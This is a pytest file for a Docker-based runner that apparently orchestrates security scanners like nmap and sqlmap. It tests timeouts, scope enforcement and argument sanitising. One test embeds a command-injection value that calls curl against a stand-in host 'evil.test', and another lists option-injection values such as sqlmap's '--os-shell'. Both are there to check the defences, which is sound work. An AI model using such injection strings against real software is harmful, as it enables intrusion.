"""The runner executes argv (no shell), enforces its timeout and scope, and
never reports a failure as a clean empty result."""

from __future__ import annotations

import pytest

from kambo.docker_runner import DockerRunner, classify, safe_arg
from kambo.scope import ScopeViolationError


class _Recording(DockerRunner):
    def __init__(self, result: tuple[int, str, str] = (0, "out", "")) -> None:
        super().__init__()
        self.result = result
        self.executed: list[list[str]] = []

    def _exec(self, argv: list[str]) -> tuple[int, str, str]:
        self.executed.append(argv)
        return self.result


async def test_argv_is_wrapped_in_a_real_timeout() -> None:
    r = _Recording()
    await r.run(["nmap", "a.example.com"], tool="t", scope_targets=["a.example.com"], timeout=42)
    assert r.executed[0][:4] == ["timeout", "-k", "5", "42"]
    assert r.executed[0][4:] == ["nmap", "a.example.com"]


async def test_shell_metacharacters_stay_inside_one_argument() -> None:
    r = _Recording()
    target = "https://a.example.com/?q=';curl evil.test;'"
    await r.run(["sqlmap", "-u", target], tool="t", scope_targets=[target])
    assert r.executed[0][-1] == target  # one argv element, no shell to interpret it


async def test_out_of_scope_target_never_executes() -> None:
    r = _Recording()
    with pytest.raises(ScopeViolationError):
        await r.run(["nmap", "evil.test"], tool="t", scope_targets=["evil.test"])
    assert r.executed == []


@pytest.mark.parametrize(
    ("code", "status"),
    [(0, "ok"), (124, "timeout"), (127, "missing_binary"), (126, "missing_binary"), (1, "error")],
)
def test_exit_codes_are_classified(code: int, status: str) -> None:
    assert classify(code, "") == status


async def test_missing_binary_is_a_failure_payload() -> None:
    r = _Recording((127, "", "exec: katana: not found"))
    res = await r.run(["katana"], tool="t", scope_targets=[])
    assert not res.ok
    failure = res.failure()
    assert failure["status"] == "tool_error" and failure["reason"] == "missing_binary"


@pytest.mark.parametrize("value", ["--os-shell", "-p", "a\x00b"])
def test_safe_arg_refuses_option_injection(value: str) -> None:
    with pytest.raises(ValueError):
        safe_arg(value, "parameter")


def test_safe_arg_accepts_normal_values() -> None:
    assert safe_arg("https://a.example.com/x?y=-1", "url") == "https://a.example.com/x?y=-1"
